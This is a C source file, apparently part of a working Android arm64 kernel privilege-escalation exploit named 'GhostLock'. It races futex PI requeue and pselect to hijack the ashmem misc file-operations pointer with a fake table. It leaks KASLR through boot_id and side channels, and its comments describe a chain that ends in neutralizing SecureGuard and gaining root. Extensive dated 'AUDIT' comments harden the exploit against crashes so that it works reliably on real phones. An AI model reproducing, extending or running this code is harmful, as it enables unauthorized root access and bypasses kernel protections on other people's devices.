#include "common.h"

uint32_t f_wait;
uint32_t f_pi_target;
uint32_t f_pi_chain;
atomic_int waiter_ready;
atomic_int waiter_waiting;
atomic_int owner_started;
atomic_int owner_chain_done;
atomic_int route_done;
atomic_int waiter_tid;
atomic_int punch_consume_go;
atomic_int punch_consume_stop;
atomic_int punch_consume_active;
atomic_int consumer_calls;
atomic_int consumer_success;
atomic_int main_route_delay_usec;
atomic_int pipe_prepare_request;
atomic_int pipe_prepare_done;
int memfd_leak;

/*
 * AUDIT A-1 (round 7, 2026-12-12): these four route functions run while
 * *ashmem_misc.fops == fake_fops (main.c:611 arms the custom write, :625 calls
 * run_main_route_threads(), :685 restores). ANY exit() from here skips
 * try_cfi_stage()'s fail: restore AND main.c's restore_real_fops_or_park(),
 * leaving a dangling file_operations table -> the next open("/dev/ashmem")
 * walks a freed table -> PANIC_ON_OOPS.
 *
 * That is the same bug class as rounds 3/4 (audit §17/§18), but it survived
 * them because main.c was never in _verify_build.py's DIRTY_WINDOW_FUNCS — the
 * "38 functions verified / BUILD-CHECK PASS" output was a false positive
 * caused by missing coverage, not by clean code.
 *
 * The fix is NOT a blind pr_error -> pr_warning replacement: the exit paths
 * below are HANDSHAKE points, and a thread that returns early without
 * publishing its flag hangs its peers forever (run_main_route_threads waits on
 * route_done, waiter_thread waits on owner_chain_done). So each failure below
 * publishes the flags its peers depend on, and route_done is written UNLESS the
 * destructive store may already have landed.
 */
void *waiter_thread(void *arg __attribute__((unused))) {
  disable_rseq_for_thread();

  int tid = (int)syscall(SYS_gettid);
  atomic_store(&waiter_tid, tid);

  if (futex_op(&f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0) != 0) {
    /*
     * AUDIT A-1: was pr_error() -> exit. This is the PI deadlock path (see
     * slide.c:402: FUTEX returns EDEADLK on this kernel by design), so it is
     * a realistic failure, not a theoretical one.
     *
     * Nothing destructive has happened yet (the store is performed inside
     * do_pselect_fake_lock_route, which we now never reach), so reporting a
     * miss via route_done is safe and lets the caller go through
     * restore_real_fops_or_park() instead of dying mid-window.
     */
    pr_warning("waiter lock chain errno=%d — aborting route (no destructive "
               "store performed)\n", errno);
    fsync(STDERR_FILENO);
    atomic_store(&waiter_ready, 1);
    atomic_store(&waiter_waiting, 1);
    /*
     * AUDIT A-8 (round 21, 2026-12-12): publish owner_started here as well.
     *
     * Without it, owner_thread's bounded wait (5000 x 1ms, keyed on
     * waiter_ready) sees waiter_ready=1 and falls through, then unconditionally
     * sets owner_started and calls FUTEX_LOCK_PI(&f_pi_chain) on the SAME lock
     * this thread just failed to lock. On a corrupted PI chain that call can
     * block indefinitely: not a CPU burn, but a thread that never returns and a
     * handshake flag that stays 0 forever.
     *
     * Publishing owner_started=1 here does NOT stop owner_thread from calling
     * FUTEX_LOCK_PI — it cannot be cancelled from outside — it only makes the
     * state honest for the caller's handshake loop (main.c:363 checks
     * waiter_waiting && owner_started) and for anyone reading the flags to
     * decide whether the route is still making progress. The real point of this
     * store is that this early-return path no longer leaves a flag permanently
     * unset while claiming to abort the route.
     */
    atomic_store(&owner_started, 1);
    atomic_store(&owner_chain_done, 1);
    atomic_store(&route_done, 1);
    return NULL;
  }

  atomic_store(&waiter_ready, 1);
  /*
   * AUDIT A-1: bounded wait. owner_thread may block forever inside
   * FUTEX_LOCK_PI (that is the exploit's deadlock mechanism), in which case
   * this loop used to spin at 1ms for the rest of the uptime.
   */
  for (int i = 0; i < 5000 && !atomic_load(&owner_started); i++) {
    usleep(1000);
  }
  if (!atomic_load(&owner_started)) {
    /*
     * AUDIT A-8 (round 21): this is the mirror case of the early return above —
     * HERE owner_started is genuinely still 0 because owner_thread never got
     * that far within 5s. Deliberately do NOT force it to 1: that flag means
     * "the owner has entered the PI chain", which is false, and the caller's
     * handshake loop (main.c:363) relies on that difference to tell "owner is
     * slow" apart from "owner is in the chain".
     *
     * What we DO publish is route_done, which is the caller's authoritative
     * "this attempt is over, stop waiting on me" signal. owner_thread keeps its
     * own bounded wait keyed on waiter_ready (already 1 at this point), so it
     * will proceed on its own schedule; if it then blocks in FUTEX_LOCK_PI that
     * is the intended permanent exploit state (it parks forever by design and
     * is never joined).
     */
    pr_warning("waiter: owner_started timeout after 5000ms — reporting route "
               "miss (owner never entered the PI chain)\n");
    fsync(STDERR_FILENO);
    atomic_store(&waiter_waiting, 1);
    atomic_store(&owner_chain_done, 1);
    atomic_store(&route_done, 1);
    return NULL;
  }

  struct timespec timeout;
  struct timespec *timeoutp = &timeout;
  /*
   * AUDIT A-1: was SYSCHK(clock_gettime(...)) = exit(-1). CLOCK_MONOTONIC is
   * always present on this kernel; treat failure as "no timeout" rather than
   * as a reason to abandon the process inside the dirty window.
   *
   * NOTE: "no timeout" must be a NULL pointer, NOT a zeroed timespec — for
   * FUTEX_WAIT_REQUEUE_PI a {0,0} timeout means "return immediately with
   * ETIMEDOUT", which would break the route instead of widening it.
   */
  if (clock_gettime(CLOCK_MONOTONIC, &timeout) != 0) {
    pr_warning("waiter: clock_gettime errno=%d — waiting without a timeout\n",
               errno);
    fsync(STDERR_FILENO);
    timeoutp = NULL;
  } else {
    timeout.tv_sec += ROUTE_WAIT_SECONDS;
  }

  atomic_store(&waiter_waiting, 1);
  futex_op(&f_wait, FUTEX_WAIT_REQUEUE_PI, 0, timeoutp, &f_pi_target, 0);

  do_pselect_fake_lock_route();
  /*
   * AUDIT A-1: route_done is published here precisely because every
   * destructive-store path is now behind us. run_main_route_threads() uses
   * it as the "you may restore now" signal.
   */
  atomic_store(&route_done, 1);

  futex_op(&f_pi_chain, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
  /* AUDIT A-1: bounded (was unbounded 1ms spin if owner_chain_done never came). */
  for (int i = 0; i < 5000 && !atomic_load(&owner_chain_done); i++) {
    usleep(1000);
  }
  return NULL;
}

void *owner_thread(void *arg __attribute__((unused))) {
  disable_rseq_for_thread();

  long lock_target = futex_op(&f_pi_target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  if (lock_target != 0) {
    /*
     * AUDIT A-1 (round 7): was pr_error() -> exit(-1) while *ashmem_misc.fops
     * was the fake table. Exiting here skips both restore owners and turns a
     * missed route into a dangling-fops panic.
     *
     * Without pi_target there is no deadlock to exploit, so this attempt is a
     * guaranteed miss — but a MISS is recoverable (main.c restores and
     * returns), whereas an exit inside the window is not. Publish the handshake
     * flags so the peers cannot hang waiting for this thread, then give up.
     */
    pr_warning("owner lock target errno=%d — route will miss, not exiting "
               "(fops still needs restoring)\n", errno);
    fsync(STDERR_FILENO);
    atomic_store(&waiter_ready, 1);
    atomic_store(&owner_started, 1);
    atomic_store(&owner_chain_done, 1);
    return NULL;
  }

  /* AUDIT A-1: bounded (was an unbounded 1ms spin). */
  for (int i = 0; i < 5000 && !atomic_load(&waiter_ready); i++) {
    usleep(1000);
  }

  atomic_store(&owner_started, 1);
  futex_op(&f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  atomic_store(&owner_chain_done, 1);

  for (;;) {
    /*
     * AUDIT D-4 (round 5, 2026-12-12): this thread lives until the PROCESS
     * dies, and the exploit deliberately parks instead of exiting
     * (park_forever()). sleep(1) therefore costs one timer wakeup per second
     * for the entire remaining uptime, on a core we may share with the
     * consumer. Nothing observes this thread after owner_chain_done (set
     * above) — waiter_thread is its only reader and it has already returned.
     * 30s is still far below any watchdog and cuts the wakeups 30x.
     */
    sleep(30);
  }
}

void *consumer_thread(void *arg __attribute__((unused))) {
  disable_rseq_for_thread();
  /*
   * AUDIT A-1 (round 7): pin_to_core() is `static inline` and SYSCHK()s
   * sched_setaffinity, i.e. an implicit exit(-1) inside the dirty window. The
   * soft variant only warns. Affinity here is a timing optimisation (keep the
   * consumer off the waiter's core); losing it degrades the route, it does not
   * justify killing the process with a fake fops table installed.
   */
  pin_to_core_soft(CONSUMER_CORE);

  int seen = 0;

  while (!atomic_load(&punch_consume_stop)) {
    int seq = atomic_load(&punch_consume_go);
    if (seq == 0 || seq == seen) {
      /*
       * AUDIT D-1 (round 5, 2026-12-12): was `__asm__ volatile("yield")`.
       * On arm64 that is the YIELD instruction: a hint that does NOT
       * deschedule the thread. This thread is pinned to CONSUMER_CORE, so
       * the old code pegged one CPU core at 100% for the whole idle part of
       * every run — i.e. between pselect attempts (each attempt re-prepares
       * the kernel page, which takes seconds) and, far worse, FOREVER when
       * the exploit parks (park_forever() keeps the process alive until
       * reboot, and the spin thread dies only with the process).
       *
       * sleep instead. The latency budget is enormous: the consumer's own
       * post-go path already sleeps 50ms (PSELECT_CONSUMER_BURST / the
       * measured a.so timing), so 500us of poll granularity cannot change
       * the PI-walk timing that actually matters.
       */
      usleep(500);
      continue;
    }

    seen = seq;
    int tid = atomic_load(&waiter_tid);
    int calls_this_seq = 0;
    while (!atomic_load(&punch_consume_stop) &&
           atomic_load(&punch_consume_go) == seq) {
      if (atomic_load(&punch_consume_stop) ||
          atomic_load(&punch_consume_go) != seq) {
        continue;
      }
      int delay_usec = atomic_load(&main_route_delay_usec);
      if (delay_usec > 0) {
        usleep((useconds_t)delay_usec);
      }
      for (int burst = 0; burst < PSELECT_CONSUMER_BURST_CALLS; burst++) {
        if (atomic_load(&punch_consume_stop) ||
            atomic_load(&punch_consume_go) != seq) {
          break;
        }
        atomic_fetch_add(&consumer_calls, 1);
        /*
         * AUDIT C-3 (2026-12-05): publish "I am inside the PI walk" so the
         * caller never frees/replaces the sprayed page under us.
         */
        atomic_store(&punch_consume_active, 1);
        int consumer_nice = PSELECT_CONSUMER_NICE;
        errno = 0;
        long sched_ret = sched_setattr_tid(tid, consumer_nice);
        /* JoinChang: if sched_setattr fails, FUTEX_LOCK_PI still walks PI. */
        if (sched_ret != 0) {
          struct timespec ft = {.tv_sec = 0, .tv_nsec = 50000000};
          long fret = futex_op(&f_pi_target, FUTEX_LOCK_PI, 0, &ft, NULL, 0);
          if (fret == 0) {
            futex_op(&f_pi_target, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
            sched_ret = 0;
          }
        }
        atomic_store(&punch_consume_active, 0);
        if (sched_ret == 0) {
          atomic_fetch_add(&consumer_success, 1);
        }
        calls_this_seq++;
        if (calls_this_seq >= CONSUMER_MAX_CALLS) {
          atomic_store(&punch_consume_go, 0);
          break;
        }
      }
    }
  }

  return NULL;
}

void reset_main_route_state(void) {
  f_wait = 0;
  f_pi_target = 0;
  f_pi_chain = 0;
  atomic_store(&waiter_ready, 0);
  atomic_store(&waiter_waiting, 0);
  atomic_store(&owner_started, 0);
  atomic_store(&owner_chain_done, 0);
  atomic_store(&route_done, 0);
  atomic_store(&waiter_tid, 0);
  atomic_store(&punch_consume_go, 0);
  atomic_store(&punch_consume_stop, 0);
  atomic_store(&punch_consume_active, 0);
  atomic_store(&consumer_calls, 0);
  atomic_store(&consumer_success, 0);
  atomic_store(&main_route_delay_usec, PSELECT_ENTER_DELAY_USEC);
  atomic_store(&pipe_prepare_request, 0);
  atomic_store(&pipe_prepare_done, 0);
  cfi_last_step = 0;
  cfi_last_errno = 0;
}

void run_main_route_threads(void) {
  reset_main_route_state();

  /*
   * AUDIT A-1 (round 7, 2026-12-12): these three were SYSCHK(pthread_create(...))
   * = printf + exit(-1), executed while *ashmem_misc.fops was already the fake
   * table. Verified in the emitted assembly: run_main_route_threads contained
   * exactly one `bl exit`, reached from .L.str.3 / .L.str.4 (the waiter/owner
   * create sites). That was the single most likely of the five dirty-window
   * exits to fire, because EAGAIN on thread creation is ordinary under memory
   * pressure and this exploit deliberately runs allocation-heavy grooms.
   *
   * A failed create must therefore degrade the route, not kill the process:
   * route_done is published so the caller proceeds to
   * restore_real_fops_or_park() (the store has not happened yet at this point),
   * and the counters stay 0 so the route is reported as a miss.
   */
  pthread_t waiter;
  pthread_t owner;
  pthread_t consumer;

  if (pthread_create(&waiter, NULL, waiter_thread, NULL) != 0) {
    /*
     * Nothing was started and no kernel store has happened (the custom write
     * is only ARMED by set_pselect_write_mode; the store is performed inside
     * do_pselect_fake_lock_route, which never runs). Returning leaves
     * consumer_success == 0, so the caller reports a miss and goes through
     * restore_real_fops_or_park() — which is a no-op here.
     */
    pr_warning("route: pthread_create(waiter) failed errno=%d — aborting route "
               "(no destructive store performed)\n", errno);
    fsync(STDERR_FILENO);
    return;
  }
  if (pthread_create(&owner, NULL, owner_thread, NULL) != 0) {
    pr_warning("route: pthread_create(owner) failed errno=%d — aborting route "
               "(no destructive store performed)\n", errno);
    fsync(STDERR_FILENO);
    /*
     * waiter_thread is blocked waiting for owner_started. Publish every flag
     * it could be waiting on so it unwinds on its own, then reap it.
     * Joining is bounded: waiter_thread's remaining waits all have deadlines.
     */
    atomic_store(&owner_started, 1);
    atomic_store(&owner_chain_done, 1);
    atomic_store(&waiter_ready, 1);
    atomic_store(&route_done, 1);
    pthread_join(waiter, NULL);
    return;
  }
  if (pthread_create(&consumer, NULL, consumer_thread, NULL) != 0) {
    /*
     * The consumer performs the PI walk, so without it the route cannot
     * succeed. Still not fatal: report a miss and let the caller restore.
     *
     * NOTE: do NOT pthread_join(owner) here. owner_thread intentionally parks
     * in `for (;;) sleep(30)` after setting owner_chain_done (it must keep
     * holding f_pi_chain — that is part of the exploit's state), so joining it
     * would block this function forever. Only waiter_thread is joinable.
     */
    pr_warning("route: pthread_create(consumer) failed errno=%d — route will "
               "miss, restoring instead of exiting\n", errno);
    fsync(STDERR_FILENO);
    atomic_store(&owner_started, 1);
    atomic_store(&owner_chain_done, 1);
    atomic_store(&waiter_ready, 1);
    atomic_store(&route_done, 1);
    pthread_join(waiter, NULL);
    return;
  }

  /*
   * AUDIT A-1 (round 7): break on route_done as well. waiter_thread now gives
   * up after a bounded wait and publishes route_done WITHOUT owner_started
   * ever becoming 1, so waiting only on the two handshake flags would hang
   * here forever — trading an exit() for a deadlock.
   */
  for (int i = 0; i < 30000; i++) {
    if (atomic_load(&route_done)) {
      break;
    }
    if (atomic_load(&waiter_waiting) && atomic_load(&owner_started)) {
      break;
    }
    usleep(1000);
  }

  /* Custom-write route uses delay=0; keep short settle before requeue. */
  usleep(20000);
  errno = 0;
  futex_op(&f_wait, FUTEX_CMP_REQUEUE_PI, 1, (void *)1, &f_pi_target, 0);

  /*
   * AUDIT A-7 (round 12, 2026-12-12): bound this wait — and make the deadline
   * SHORTER than the operator's kill deadline.
   *
   * do_pselect_fake_lock_route() can legitimately block (it drives the
   * pselect/PI walk), and if it never returns, route_done is never published.
   * The pre-round-7 unbounded loop then spun here at 2ms forever with a fake
   * fops table installed.
   *
   * Round 7 added a 150s deadline here but still executed
   * `pthread_join(waiter, NULL)` unconditionally further down. That
   * "protection" was fake for two independent reasons:
   *
   *   1. 150s > tools/start.sh's default 115s SIGKILL, so on the normal
   *      operator path the branch could NEVER run — it was dead code that
   *      only looked like a guard.
   *   2. Whenever it did run (manual `LD_PRELOAD=... /system/bin/true` with no
   *      `timeout`, or GHOSTLOCK_TIMEOUT=200), it printed "restoring instead
   *      of spinning" and then blocked in join(waiter) anyway. waiter_thread
   *      sits in do_pselect_fake_lock_route(), whose worst case is far beyond
   *      150s: PSELECT_CFI_ROUTE_ATTEMPTS=24 x PSELECT_TIMEOUT_SEC=5 is 120s
   *      of pselect alone, plus FOPS_KERNEL_PAGE_SETUP_ATTEMPTS=72 page-prep
   *      retries and PIPE_MAX_ATTEMPTS=12 install retries. So the log lied,
   *      and the caller never reached restore_real_fops_or_park() — the only
   *      authority that puts the real fops table back. start.sh's SIGKILL
   *      then lands inside the dirty window -> dangling fops -> panic.
   *
   * 90s at 1ms: start.sh kills at 115s, leaving ~25s for the caller's
   * restore_real_fops_or_park() (a configfs read + write, sub-second) and its
   * recovery logging. A deadline that can never fire before the kill is not a
   * deadline.
   */
  int route_completed = 0;
  int waiter_abandoned = 0;
  for (int i = 0; i < 90000; i++) { /* 90s at 1ms; start.sh kills at 115s */
    if (atomic_load(&route_done)) {
      route_completed = 1;
      break;
    }
    if (atomic_exchange(&pipe_prepare_request, 0)) {
      pipebuf_page_base = prepare_pipe_buffer_page();
      atomic_store(&pipe_prepare_done, 1);
    }
    usleep(1000);
  }
  if (!route_completed) {
    /*
     * The route is still in flight inside waiter_thread and we stop waiting
     * for it here — that is the whole point of A-7. The main thread takes
     * over the restore duty; the waiter becomes an orphan that dies with the
     * process.
     */
    waiter_abandoned = 1;
    pr_warning("route: route_done timeout after 90s — abandoning waiter, "
               "main thread restores fops from here\n");
    fsync(STDERR_FILENO);
  } else if (atomic_exchange(&pipe_prepare_request, 0)) {
    pipebuf_page_base = prepare_pipe_buffer_page();
    atomic_store(&pipe_prepare_done, 1);
  }

  /*
   * AUDIT D-1 (round 5, 2026-12-12): retire the consumer instead of leaking it.
   *
   * punch_consume_stop was only ever STORED as 0 (main.c:151 here and
   * fops.c:492) and never as 1 anywhere in the tree, so consumer_thread's
   * outer `while (!punch_consume_stop)` could not terminate. Once
   * run_main_route_threads() returns, the PI walk is finished for good —
   * every do_pselect_fake_lock_route() route attempt (and the try_cfi_stage()
   * it calls) runs INSIDE waiter_thread, i.e. before route_done is set — so
   * nothing needs the consumer afterwards.
   *
   * Why this matters for power: the exploit never exits on the park paths
   * (park_forever() holds the process until reboot). An unretired consumer
   * would keep waking forever in the process that is deliberately parked, so
   * the cost outlives the run by the whole uptime. Join is deterministic:
   * the loop body sleeps at most 500us and re-checks the flag each pass.
   *
   * AUDIT A-7 (round 12): on the abandoned-waiter path the waiter may still be
   * inside that PI walk when the consumer is retired here. That can only abort
   * a route we have already given up on — the caller restores the real fops
   * table regardless — whereas leaving the consumer running would keep it
   * touching f_wait/f_pi_target across the restore. Keep this join.
   */
  atomic_store(&punch_consume_stop, 1);

  /*
   * AUDIT A-7 (round 12): warn BEFORE the (bounded) consumer join so the
   * "restore NOW" message is not delayed behind any cleanup.
   */
  if (waiter_abandoned) {
    pr_warning("route: waiter ABANDONED (still inside do_pselect_fake_lock_"
               "route) — caller must restore fops NOW\n");
    fsync(STDERR_FILENO);
  }

  pthread_join(consumer, NULL);

  /*
   * AUDIT A-1 (round 7) / AUDIT A-7 (round 12, 2026-12-12): join topology.
   *
   * consumer_thread: ALWAYS joined. It is bounded — punch_consume_stop is set
   * above and its loop body sleeps at most 500us between checks, so the join
   * is deterministic even on the abandoned path.
   *
   * waiter_thread: joined ONLY when it actually finished (route_completed).
   * On the timeout path we deliberately do NOT join it. pthread_join has no
   * timeout, and waiter is stuck inside do_pselect_fake_lock_route(), which
   * can run for hundreds of seconds (24 x 5s pselect + 72 page-prep retries +
   * 12 install retries). Joining it would re-create the very hang A-7 is
   * about: start.sh's 115s SIGKILL lands mid-window, the process dies with a
   * fake fops table installed, and the next open("/dev/ashmem") walks freed
   * memory -> PANIC_ON_OOPS.
   *
   * Orphaning it is safe by construction:
   *   - the caller's restore_real_fops_or_park() is the single restore
   *     authority and does not depend on waiter having returned (it re-reads
   *     the slot via configfs, it does not consult waiter state);
   *   - this function is only reached after the destructive store has either
   *     completed or failed, and the restore reflects the slot either way;
   *   - the waiter dies with the process (the exploit either parks forever or
   *     exits through the barrier), so it cannot outlive the window messily.
   * Cleanup must never block recovery — the old code got that backwards.
   *
   * owner_thread: NEVER joined, on any path. It ends in `for (;;) sleep(30)`
   * while holding f_pi_chain — that is deliberate, permanent exploit state
   * (see owner_thread's own comment). Joining it blocks this function forever.
   * Do not add a join here.
   *
   * Net shape in the emitted assembly: `bl pthread_join` appears TWICE inside
   * this function (consumer, then the gated waiter) — a gated join is still a
   * call site. That is correct and expected. What must hold is that the
   * ABANDONED path reaches only the consumer join and never the waiter join;
   * verified on the .s: the warn block does `ldr x0, [sp,#8]` (consumer
   * handle) and `b .LBB4_8`, jumping PAST the `ldur x0, [x29,#-8]` that loads
   * the waiter handle. So the timeout path cannot join waiter even though the
   * `bl` instruction is shared by both paths.
   */
  if (!waiter_abandoned) {
    pthread_join(waiter, NULL);
  }
}



/*
 * AUDIT C-1/C-2/C-3 (round 2, 2026-12-05): single exit barrier for the fake
 * fops table.
 *
 * The destructive custom route installs *ashmem_misc.fops = fake_fops. If the
 * process exits while that pointer is live, the sprayed page is recycled and
 * the next open("/dev/ashmem") walks a freed table -> PANIC_ON_OOPS.
 *
 * The first fix round tried to handle this, but every "stay alive" branch sat
 * behind a pr_error() (which exits) and the gate flag was only assigned after
 * such an exit, so the whole block was dead code — proven from the compiled
 * assembly, where `sleep(3600)` was not emitted at all.
 *
 * This helper must therefore be called BEFORE any path that could return, and
 * it never returns while the kernel is unclean: it restores + verifies, and
 * parks forever if it cannot.
 */
static void restore_real_fops_or_park(void) {
  char *sc = getenv("GHOSTLOCK_FOPS_SKIP_CFI");
  int skip = sc && sc[0] == '1';
  if (!misc_fops_maybe_fake && !skip) {
    return; /* nothing we know of is installed */
  }
  /*
   * Re-read the slot rather than trusting the flag: if try_cfi_stage already
   * verified the real table, this is a no-op and we must not touch anything.
   */
  int rfd = open_ashmem_device();
  if (rfd < 0) {
    fsync(STDERR_FILENO);
    park_forever("cannot open /dev/ashmem to restore *ashmem_misc.fops.");
  }
  uint64_t real_fops =
      kaslr_done ? canon_addr(ASHMEM_FOPS) : p0_data_alias(ASHMEM_FOPS);
  uint64_t cur = 0;
  ssize_t cur_r = configfs_read_once(
      rfd, data_addr(ASHMEM_MISC_FOPS), &cur, sizeof(cur));
  if (cur_r == (ssize_t)sizeof(cur) && cur == real_fops) {
    pr_info("【清理】misc.fops 已是真实表，无需恢复\n");
    fsync(STDERR_FILENO);
    misc_fops_maybe_fake = 0;
    close(rfd);
    return;
  }
  ssize_t wr = configfs_write_once(
      rfd, data_addr(ASHMEM_MISC_FOPS), &real_fops, sizeof(real_fops));
  uint64_t chk = 0;
  ssize_t rr = configfs_read_once(
      rfd, data_addr(ASHMEM_MISC_FOPS), &chk, sizeof(chk));
  if (wr == (ssize_t)sizeof(real_fops) && rr == (ssize_t)sizeof(chk) &&
      chk == real_fops) {
    pr_success("【清理】已恢复真实 misc.fops（避免悬空 fops）\n");
    fsync(STDERR_FILENO);
    misc_fops_maybe_fake = 0;
    close(rfd);
    return;
  }
  pr_warning("【失败 清理】misc.fops 恢复失败 (w=%zd r=%zd cur=%016llx "
             "got=%016llx want=%016llx)\n",
             wr, rr, (unsigned long long)cur, (unsigned long long)chk,
             (unsigned long long)real_fops);
  fsync(STDERR_FILENO);
  /* Leave the fd open on purpose: closing it is harmless, but we are not
   * returning, so there is nothing to leak. */
  park_forever("*ashmem_misc.fops could not be restored to the real table; "
               "exiting would recycle the page the kernel still points at.");
}

int run_exploit(int argc, char **argv) {
  (void)argc;
  (void)argv;

  disable_rseq_for_thread();
  /*
   * AUDIT C-4 (round 2, 2026-12-05): install crash guards before anything can
   * leave the kernel half-modified. From here on SIGINT (Ctrl-C), SIGTERM
   * (the documented `timeout 115` wrapper), SIGHUP, SIGQUIT and SIGPIPE park
   * the process instead of killing it — a kill during the fake-fops window
   * frees the sprayed page while *misc.fops still points into it.
   */
  install_crash_guards();
  set_unbuffer();
  write(STDOUT_FILENO, "EXPLOIT_START\n", 14);
  log_startup_context();
  write(STDOUT_FILENO, "POST_LOG_STARTUP\n", 18);
  init_ashmem_path();
  write(STDOUT_FILENO, "POST_INIT_ASHMEM\n", 18);
  pin_to_core(CORE);
  write(STDOUT_FILENO, "POST_PIN_CORE\n", 15);

  /*
   * PRIMARY = a.so chain:
   *   1) slide_leak_kernel_base → GhostLock pselect/boot_id → real KIMAGE
   *      (perf IP-sampling removed 2026-08-19: shell has no CAP_PERFMON)
   *   2) prepare FOPS page → run_main_route_threads (CFI)
   *   3) install_pipe_physrw → secureguard neutralize → UMH root
   * Other:
   *   GHOSTLOCK_SLIDE_ONLY=1 (leak experiment only)
   */
  {
    char *slide_only = getenv("GHOSTLOCK_SLIDE_ONLY");
    if (slide_only && slide_only[0] == '1') {
      pr_info("SLIDE_ONLY mode: boot_id writeback experiment\n");
      if (!slide_leak_kernel_base()) {
        pr_warning("SLIDE_ONLY: leak/stages failed\n");
        fsync(STDERR_FILENO);
        return 1;
      }
      pr_success("SLIDE_ONLY: done kaslr_done=%d base=%016zx slide=%016zx\n",
                 kaslr_done, kaslr_base, kaslr_slide);
      return kaslr_done ? 0 : 2;
    }
  }

  /*
   * ARM64 PRFM timing scan REMOVED 2026-08-19: PRFM is an async hint —
   * single-instruction timing is always 0 ticks on this SoC (live-proven
   * avg=0 clear=0), the approach is architecturally dead. See
   * exploit-backup-20260819 for the old code.
   */

  /*
   * Side-channel probe only (KernelSnitch heap pointer / pipe page).
   * EntryBleed is x86/Intel; this device is arm64 Qualcomm.
   * KS returns physmap DPM addresses (0xffffff80…), NOT text KIMAGE.
   * No FOPS/root; kill prepare child and exit.
   */
  {
    char *ks_only = getenv("GHOSTLOCK_KERNELSNITCH_ONLY");
    if (ks_only && ks_only[0] == '1') {
      pr_info("KERNELSNITCH_ONLY: side-channel mm/pipe page leak (no root)\n");
      fsync(STDERR_FILENO);
      uintptr_t base = prepare_pipe_buffer_page();
      /* cleanup_kernelsnitch() already ran inside prepare; do not touch ks. */
      int is_p0 = base && ((base & 0xfffffff000000000ULL) == 0xffffff8000000000ULL);
      int is_kimg =
          base && ((base >> 48) == 0xffff) &&
          ((base & 0xfffffff000000000ULL) != 0xffffff8000000000ULL);
      dprintf(STDERR_FILENO,
              "[*] KERNELSNITCH_ONLY page_base=%016zx is_physmap=%d is_kimage=%d\n",
              base, is_p0, is_kimg);
      fsync(STDERR_FILENO);
      if (pipe_prepare_child > 0) {
        kill(pipe_prepare_child, SIGKILL);
        waitpid(pipe_prepare_child, NULL, 0);
        pipe_prepare_child = -1;
      }
      if (!base || base == (uintptr_t)-1) {
        /* AUDIT A-10 (round 24): diagnostic path, but exit(-1) here still
         * destroys the process rather than reporting a miss. Warn + return. */
        pr_warning("KERNELSNITCH_ONLY: leak failed — 不再 exit\n");
        fsync(STDERR_FILENO);
        return 4;
      }
      if (is_p0) {
        pr_success("KERNELSNITCH_ONLY: physmap heap page OK (not text KIMAGE)\n");
        return 0;
      }
      pr_warning("KERNELSNITCH_ONLY: unexpected address class\n");
      return 2;
    }
  }

  /*
   * KASLR / pointer leak: pselect + boot_id ONLY (perf path removed
   * 2026-08-19 — GHOSTLOCK_PERF_ONLY / GHOSTLOCK_USE_PERF are no longer
   * read anywhere).
   * Leak-only (print boot_id ptr, exit): GHOSTLOCK_BOOT_ID_LEAK_ONLY=1.
   * Force base (root oracle / same-boot only):
   *   GHOSTLOCK_FORCE_KASLR_BASE=0xffffffc0........  (_stext from kallsyms)
   */
  {
    char *force_base = getenv("GHOSTLOCK_FORCE_KASLR_BASE");
    if (force_base && force_base[0]) {
      char *end = NULL;
      unsigned long long tb = strtoull(force_base, &end, 0);
      if (end != force_base && tb && apply_kimage_base((uint64_t)tb)) {
        pr_success("FORCE_KASLR_BASE applied base=%016zx slide=%016zx "
                   "(same-boot only; do not reuse across reboot)\n",
                   kaslr_base, kaslr_slide);
        /*
         * Safer defaults under FORCE (oracle path): single attempt unless
         * operator overrides. Avoid 3–24 retries that multi-panic a phone.
         * Ladder: FOPS_DRYRUN=1 → FOPS_SKIP_CFI=1 → full CFI.
         */
        if (!getenv("GHOSTLOCK_FOPS_MAX_ATTEMPTS")) {
          setenv("GHOSTLOCK_FOPS_MAX_ATTEMPTS", "1", 0);
          pr_info("FORCE: default GHOSTLOCK_FOPS_MAX_ATTEMPTS=1\n");
        }
        /* custom FOPS: delay must stay 0 (50ms reboots on PKJ110). */
        if (!getenv("PSELECT_ROUTE_DELAY_USEC")) {
          setenv("PSELECT_ROUTE_DELAY_USEC", "0", 0);
          pr_info("FORCE: default PSELECT_ROUTE_DELAY_USEC=0 (custom-safe)\n");
        }
        fsync(STDERR_FILENO);
        goto aso_after_kaslr;
      }
      /* AUDIT A-10 (round 24): diagnostic knob; warn + return, never exit. */
      pr_warning("FORCE_KASLR_BASE invalid or apply failed: %s — 不再 exit\n",
                 force_base);
      fsync(STDERR_FILENO);
      return 3;
    }
  }

  /*
   * FOPS PI topology test WITHOUT KIMAGE / without root:
   * prepare FOPS page (handlers zeroed when kaslr_done=0), run main route
   * with SKIP_CFI. Proves parent-store hijack of ashmem_misc.fops survives.
   * Does NOT call through fake_fops text (no try_cfi).
   */
  {
    char *pi_only = getenv("GHOSTLOCK_FOPS_PI_ONLY");
    if (pi_only && pi_only[0] == '1') {
      /*
       * Audit SANITY3 template (device-alive):
       *   PAGE_PAYLOAD_SLIDE + main_route + stack mode=1 left-write
       * Default: *misc.fops = page_base|color
       * TARGET=bootid: boot_id←loggers
       * TARGET=fops:   *misc.fops = fake_fops (zero leaf region on slide page)
       */
      pr_info("FOPS_PI_ONLY: SLIDE page + stack left-write (SANITY3 class)\n");
      fsync(STDERR_FILENO);
      kaslr_done = 0;
      setenv("GHOSTLOCK_FOPS_SKIP_CFI", "1", 1);
      if (!getenv("GHOSTLOCK_FOPS_MAX_ATTEMPTS"))
        setenv("GHOSTLOCK_FOPS_MAX_ATTEMPTS", "1", 0);
      if (!getenv("PSELECT_ROUTE_DELAY_USEC"))
        setenv("PSELECT_ROUTE_DELAY_USEC", "0", 0);

      pin_to_core(CORE);
      clear_pselect_write();
      page_base = prepare_good_kernel_page(PAGE_PAYLOAD_SLIDE);
      if (!page_base || !fake_task || !fake_lock) {
        /* AUDIT A-10 (round 24): diagnostic path; warn + return, never exit. */
        pr_warning("FOPS_PI_ONLY: page prepare failed — 不再 exit\n");
        fsync(STDERR_FILENO);
        return 1;
      }
      fake_fops = page_base + FOPS_TABLE_OFF; /* zero from skb memset */

      pselect_child_node = 0;
      {
        char *tgt = getenv("GHOSTLOCK_FOPS_PI_TARGET");
        uintptr_t target = data_addr(ASHMEM_MISC_FOPS);
